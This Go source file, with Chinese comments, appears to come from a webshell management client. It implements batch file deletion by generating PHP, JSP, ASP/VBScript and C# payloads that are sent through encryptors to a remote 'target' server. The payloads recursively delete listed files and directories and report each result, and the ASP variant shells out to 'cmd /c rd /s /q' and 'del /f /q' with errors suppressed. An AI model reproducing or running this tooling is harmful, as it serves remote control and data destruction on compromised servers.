package fileops

import (
	"context"
	"regexp"
	"strconv"
	"strings"

	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
)

// 本文件实现多选批量删除：源码型载荷（PHP/JSP 源码/ASP/.NET 源码）
// 在目标端脚本里循环删除，一次发包；ASEX 执行器模式（JSP/.NET 的
// jpsexec op 只有单路径操作、无批量 op）回退到逐项 Delete 复用已
// 验证的单删逻辑。目标端逐项输出 "<序号>:OK"/"<序号>:FAIL"，序号是
// 本文件内部的有效项下标（空路径项已预先剔除并单独判失败）。

// DeleteItem 是批量删除的一项（与 API 层 JSON 形状一致）。
type DeleteItem struct {
	Path        string `json:"path"`
	IsDirectory bool   `json:"isDirectory"`
}

// batchDeleteLineRe 匹配目标端逐项回执行。
var batchDeleteLineRe = regexp.MustCompile(`(?m)^(\d+):(OK|FAIL)\r?$`)

// DeleteBatch 删除 items 中的全部文件/目录，逐项返回结果（与输入等长）。
func (s *Service) DeleteBatch(ctx context.Context, card *model.Card, items []DeleteItem) []OpResult {
	defer s.invalidateListCache(card)

	results := make([]OpResult, len(items))
	var pend []batchPendingItem
	for i, it := range items {
		if strings.TrimSpace(it.Path) == "" {
			results[i] = failResult("删除失败: 路径为空", "")
			continue
		}
		pend = append(pend, batchPendingItem{orig: i, path: normPath(it.Path), isDir: it.IsDirectory})
	}
	if len(pend) == 0 {
		return results
	}

	done := make([]bool, len(items))
	if payload := batchDeletePayload(card, pendPaths(pend)); payload != "" {
		// 一次发包删全部：超时按传输级上限（最多 1000 项的目录递归删除）。
		resp := s.exec(ctx, card, payload, TimeoutTransfer)
		for _, m := range batchDeleteLineRe.FindAllStringSubmatch(resp.RawBody, -1) {
			idx, err := strconv.Atoi(m[1])
			if err != nil || idx < 0 || idx >= len(pend) || done[pend[idx].orig] {
				continue
			}
			orig := pend[idx].orig
			done[orig] = true
			if m[2] == "OK" {
				results[orig] = okResult(deleteSuccessMsg(pend[idx].isDir))
			} else {
				results[orig] = failResult(deleteWhat(pend[idx].isDir)+"删除失败: 目标端报告删除失败", "")
			}
		}
	}

	// 未得到逐项回执的项（执行器模式无批量载荷、批量脚本整体失败、
	// 响应被截断等）逐项走已验证的单删路径。重复删除是幂等的：
	// 各语言单删都是按"删后不存在"判成功，已删项再删一次仍为 OK。
	for _, pd := range pend {
		if !done[pd.orig] {
			results[pd.orig] = s.Delete(ctx, card, items[pd.orig].Path, pd.isDir)
		}
	}
	return results
}

// batchPendingItem 是通过空路径预检的有效项（path 已 normPath）。
type batchPendingItem struct {
	orig  int
	path  string
	isDir bool
}

func pendPaths(pend []batchPendingItem) []DeleteItem {
	out := make([]DeleteItem, len(pend))
	for i, pd := range pend {
		out[i] = DeleteItem{Path: pd.path, IsDirectory: pd.isDir}
	}
	return out
}

func deleteWhat(isDir bool) string {
	if isDir {
		return "目录"
	}
	return "文件"
}

func deleteSuccessMsg(isDir bool) string { return deleteWhat(isDir) + "删除成功" }

// batchDeletePayload 组装目标端循环删除载荷；返回 "" 表示该模式没有
// 批量载荷（ASEX 执行器模式或不支持的语言），由 DeleteBatch 逐项单删。
func batchDeletePayload(card *model.Card, items []DeleteItem) string {
	if len(items) == 0 {
		return ""
	}
	lang := langOf(card)
	switch lang {
	case "PHP":
		return phpBatchDeletePayload(items)
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			return ""
		}
		return jspBatchDeletePayload(items)
	case "ASP":
		return aspBatchDeletePayload(items)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			return ""
		}
		return csBatchDeletePayload(csDialectOf(card), items)
	default:
		return ""
	}
}

// phpBatchDeletePayload：$items[i] = [路径, 是否目录]，逐项回执 "i:OK|FAIL"。
func phpBatchDeletePayload(items []DeleteItem) string {
	var b strings.Builder
	b.WriteString("function __asp_bd_rrmdir($dir) {" +
		"if (is_dir($dir)) {" +
		"$objects = scandir($dir);" +
		"foreach ($objects as $object) {" +
		"if ($object != '.' && $object != '..') {" +
		"if (is_dir($dir . '/' . $object)) __asp_bd_rrmdir($dir . '/' . $object);" +
		"else @unlink($dir . '/' . $object);" +
		"}" +
		"}" +
		"@rmdir($dir);" +
		"}" +
		"}" +
		"$__bdItems = array(")
	for i, it := range items {
		if i > 0 {
			b.WriteString(",")
		}
		dir := "0"
		if it.IsDirectory {
			dir = "1"
		}
		b.WriteString("array('" + sanitizePath(it.Path, "PHP") + "'," + dir + ")")
	}
	b.WriteString(");")
	b.WriteString("foreach ($__bdItems as $__bdI => $__bdIt) {" +
		"if ($__bdIt[1]) { __asp_bd_rrmdir($__bdIt[0]); echo $__bdI . ':' . (is_dir($__bdIt[0]) ? 'FAIL' : 'OK') . \"\\n\"; }" +
		"else { @unlink($__bdIt[0]); echo $__bdI . ':' . (file_exists($__bdIt[0]) ? 'FAIL' : 'OK') . \"\\n\"; }" +
		"}")
	return b.String()
}

// jspBatchDeletePayload：JSP scriptlet 源码模式的循环删除（ASEX 模式不走这里）。
func jspBatchDeletePayload(items []DeleteItem) string {
	var paths, dirs strings.Builder
	for i, it := range items {
		if i > 0 {
			paths.WriteString(",")
			dirs.WriteString(",")
		}
		paths.WriteString("\"" + sanitizePath(it.Path, "JSP") + "\"")
		if it.IsDirectory {
			dirs.WriteString("true")
		} else {
			dirs.WriteString("false")
		}
	}
	return "String[] __bdP = {" + paths.String() + "};" +
		"boolean[] __bdD = {" + dirs.String() + "};" +
		"for (int __bdI = 0; __bdI < __bdP.length; __bdI++) {" +
		"try {" +
		"if (__bdD[__bdI]) {" +
		"java.nio.file.Files.walk(java.nio.file.Paths.get(__bdP[__bdI]))" +
		".sorted(java.util.Comparator.reverseOrder())" +
		".forEach(x -> { try { java.nio.file.Files.deleteIfExists(x); } catch (Exception e) {} });" +
		"} else {" +
		"java.nio.file.Files.deleteIfExists(java.nio.file.Paths.get(__bdP[__bdI]));" +
		"}" +
		"out.println(__bdI + \":\" + (java.nio.file.Files.exists(java.nio.file.Paths.get(__bdP[__bdI])) ? \"FAIL\" : \"OK\"));" +
		"} catch (Exception __bdE) { out.println(__bdI + \":FAIL\"); }" +
		"}"
}

// aspBatchDeletePayload：VBScript 循环删除。约束与 aspDeleteScript 相同：
// Execute 上下文不能定义 Function/Sub，全部内联多行块；
// cmd del/rd + FSO 双身份兜底逻辑逐项复刻（见 aspDeleteScript 头注释）。
func aspBatchDeletePayload(items []DeleteItem) string {
	var pathExprs, dirExprs strings.Builder
	for i, it := range items {
		if i > 0 {
			pathExprs.WriteString(", ")
			dirExprs.WriteString(", ")
		}
		pathExprs.WriteString(vbsString(it.Path))
		if it.IsDirectory {
			dirExprs.WriteString("True")
		} else {
			dirExprs.WriteString("False")
		}
	}
	var s strings.Builder
	s.WriteString("Response.CodePage = 936\n")
	s.WriteString("Response.Charset = \"GB2312\"\n")
	s.WriteString("Dim fso, sh, q, rc, ok, bdPaths, bdDirs, bdI, bdP, bdIsDir\n")
	s.WriteString("Set fso = CreateObject(\"Scripting.FileSystemObject\")\n")
	s.WriteString("Set sh = CreateObject(\"WScript.Shell\")\n")
	s.WriteString("q = Chr(34)\n")
	s.WriteString("bdPaths = Array(" + pathExprs.String() + ")\n")
	s.WriteString("bdDirs = Array(" + dirExprs.String() + ")\n")
	s.WriteString("For bdI = 0 To UBound(bdPaths)\n")
	s.WriteString("  bdP = bdPaths(bdI)\n")
	s.WriteString("  bdIsDir = bdDirs(bdI)\n")
	s.WriteString("  ok = False\n")
	s.WriteString("  On Error Resume Next\n")
	s.WriteString("  If bdIsDir Then\n")
	s.WriteString("    rc = sh.Run(\"cmd /c rd /s /q \" & q & Replace(bdP, \"/\", \"\\\") & q & \" >nul 2>&1\", 0, True)\n")
	s.WriteString("  Else\n")
	s.WriteString("    rc = sh.Run(\"cmd /c del /f /q \" & q & Replace(bdP, \"/\", \"\\\") & q & \" >nul 2>&1\", 0, True)\n")
	s.WriteString("  End If\n")
	s.WriteString("  If bdIsDir Then\n")
	s.WriteString("    If fso.FolderExists(bdP) Then fso.DeleteFolder bdP, True\n")
	s.WriteString("  Else\n")
	s.WriteString("    If fso.FileExists(bdP) Then fso.DeleteFile bdP, True\n")
	s.WriteString("  End If\n")
	s.WriteString("  Err.Clear\n")
	s.WriteString("  rc = sh.Run(\"cmd /c if exist \" & q & Replace(bdP, \"/\", \"\\\") & q & \" (exit /b 1) else (exit /b 0)\", 0, True)\n")
	s.WriteString("  If bdIsDir Then\n")
	s.WriteString("    If Err.Number = 0 And rc = 0 And Not fso.FolderExists(bdP) Then ok = True\n")
	s.WriteString("  Else\n")
	s.WriteString("    If Err.Number = 0 And rc = 0 And Not fso.FileExists(bdP) Then ok = True\n")
	s.WriteString("  End If\n")
	s.WriteString("  If ok Then\n")
	s.WriteString("    Response.Write bdI & \":OK\" & vbCrLf\n")
	s.WriteString("  Else\n")
	s.WriteString("    Response.Write bdI & \":FAIL\" & vbCrLf\n")
	s.WriteString("  End If\n")
	s.WriteString("Next\n")
	s.WriteString("On Error Goto 0")
	return s.String()
}

// csBatchDeletePayload：C# 源码模式的循环删除，语义与 csgen.Rm 一致
// （目录递归删、文件删；不存在记 FAIL）。
func csBatchDeletePayload(d csgen.Dialect, items []DeleteItem) string {
	var paths strings.Builder
	for i, it := range items {
		if i > 0 {
			paths.WriteString(", ")
		}
		paths.WriteString(csgen.CSString(it.Path))
	}
	body := "    string[] __bdP = { " + paths.String() + " };\n" +
		"    for (int __bdI = 0; __bdI < __bdP.Length; __bdI++) {\n" +
		"        var __bdPath = __bdP[__bdI];\n" +
		"        try {\n" +
		"            if (Directory.Exists(__bdPath)) Directory.Delete(__bdPath, true);\n" +
		"            else if (File.Exists(__bdPath)) File.Delete(__bdPath);\n" +
		"            else { r.Write(__bdI + \":FAIL\\n\"); continue; }\n" +
		"            r.Write(__bdI + \":OK\\n\");\n" +
		"        } catch (Exception) { r.Write(__bdI + \":FAIL\\n\"); }\n" +
		"    }\n"
	return csWrapBody(d, "", body)
}
